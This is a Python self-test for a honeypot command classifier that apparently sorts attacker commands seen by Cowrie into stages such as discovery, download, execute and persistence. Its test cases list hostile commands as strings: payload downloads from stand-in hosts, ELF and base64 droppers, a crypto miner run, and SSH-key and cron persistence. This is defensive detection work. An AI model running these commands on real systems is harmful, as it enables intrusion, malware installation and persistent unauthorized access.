"""
Self-test for the classifier (rules.py + classifier.py). It only matches
strings: it does not start Cowrie, touch the network or run any file.

Run it with plain Python 3.10+ (no Docker, no Cowrie needed), from shared/cowrie-overlay:
    python -m adaptive.selftest
or inside the official image, from the repo root:
    docker run --rm -v "$(pwd)/shared/cowrie-overlay/adaptive:/cowrie/cowrie-git/src/cowrie/adaptive:ro" cowrie/cowrie:3.1.2 -m cowrie.adaptive.selftest

Exit code 0 = every case gave the expected rules and stage.
"""

from __future__ import annotations

import sys

from . import classifier


def redirect(target: str, fd: int = 1) -> dict:
    """A redirect in the same shape Cowrie's parser (shell/parser.py) produces."""
    return {"type": "file", "fd": fd, "target": target, "append": True}


# (command words, redirects, runs a dropped file?, expected rule ids, expected stage)
CASES = [
    (["echo", "ok"], [], False, {"echo-probe"}, "UNCLASSIFIED"),
    (["uname", "-a"], [], False, {"system-info"}, "DISCOVERY"),
    (["cat", "/proc/cpuinfo"], [], False, {"system-info-files"}, "DISCOVERY"),
    (["ls", "-la"], [], False, {"files"}, "DISCOVERY"),
    (["curl", "-s", "ipinfo.io/ip"], [], False, {"public-ip-lookup"}, "DISCOVERY"),
    (["dig", "+short", "myip.opendns.com", "@resolver1.opendns.com"], [], False, {"public-ip-lookup"}, "DISCOVERY"),
    (["wget", "-qO-", "http://1.2.3.4/x.sh"], [], False, {"http-download"}, "DOWNLOAD"),
    (["wget", "1.2.3.4/bins/x86"], [], False, {"http-download"}, "DOWNLOAD"),
    (["busybox", "wget", "http://evil.example/a"], [], False, {"http-download"}, "DOWNLOAD"),
    (["sudo", "-u", "root", "curl", "-o", "/tmp/m", "https://h.example/xmrig"], [], False, {"http-download"}, "DOWNLOAD"),
    (["tftp", "-g", "-r", "x", "1.2.3.4"], [], False, {"tftp-download"}, "DOWNLOAD"),
    (["scp", "-t", "/tmp"], [], False, {"scp-upload"}, "DOWNLOAD"),
    (["echo", "-ne", r"\x7f\x45\x4c\x46"], [redirect("/tmp/.d")], False, {"echo-probe", "echo-dropper"}, "DOWNLOAD"),
    (["echo", "-ne", r"\x7f\x45"], [redirect("/dev/null", 2)], False, {"echo-probe"}, "UNCLASSIFIED"),
    (["base64", "-d"], [redirect("/tmp/b")], False, {"base64-dropper"}, "DOWNLOAD"),
    (["./xmrig", "-o", "stratum+tcp://pool:3333", "--donate-level", "1"], [], True, {"miner", "run-dropped-file"}, "EXECUTE"),
    (["nohup", "./x", "&"], [], True, {"run-dropped-file"}, "EXECUTE"),
    (["timeout", "10", "./x"], [], True, {"run-dropped-file"}, "EXECUTE"),
    (["pkill", "-9", "xmrig"], [], False, set(), None),
    (["echo", "ssh-rsa AAAA"], [redirect(".ssh/authorized_keys")], False, {"echo-probe", "ssh-key"}, "PERSISTENCE"),
    (["tee", "-a", "/root/.ssh/authorized_keys"], [], False, {"ssh-key"}, "PERSISTENCE"),
    (["cp", "/tmp/k", "/root/.ssh/authorized_keys"], [], False, {"ssh-key"}, "PERSISTENCE"),
    (["chattr", "+ia", ".ssh"], [], False, {"ssh-key-lock"}, "PERSISTENCE"),
    (["crontab", "-"], [], False, {"crontab-install"}, "PERSISTENCE"),
    (["crontab", "/tmp/c"], [], False, {"crontab-install"}, "PERSISTENCE"),
    (["crontab", "-l"], [], False, set(), None),
    (["crontab", "-r"], [], False, set(), None),
    (["crontab", "-u", "root", "-l"], [], False, set(), None),
    (["echo", "* * * * * /tmp/x"], [redirect("/etc/crontab")], False, {"echo-probe", "cron-files"}, "PERSISTENCE"),
    (["chpasswd"], [], False, {"change-password"}, "PERSISTENCE"),
    (["useradd", "-m", "x"], [], False, {"add-user"}, "PERSISTENCE"),
    (["cd", "/tmp"], [], False, set(), None),
    (["chmod", "+x", "x"], [], False, set(), None),
]


def main() -> int:
    failures = 0
    for words, redirects, dropped, want_rules, want_stage in CASES:
        matches = classifier.classify(classifier.unwrap(words), redirects, runs_dropped_file=dropped)
        got_rules = {m.rule_id for m in matches}
        got_stage = classifier.highest_stage(matches)
        ok = got_rules == want_rules and got_stage == want_stage
        failures += 0 if ok else 1
        mark = "ok  " if ok else "FAIL"
        print(f"{mark} {' '.join(words)[:50]:52} {sorted(got_rules)} {got_stage}")
        if not ok:
            print(f"     expected {sorted(want_rules)} {want_stage}")
    print(f"{len(CASES) - failures}/{len(CASES)} passed")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
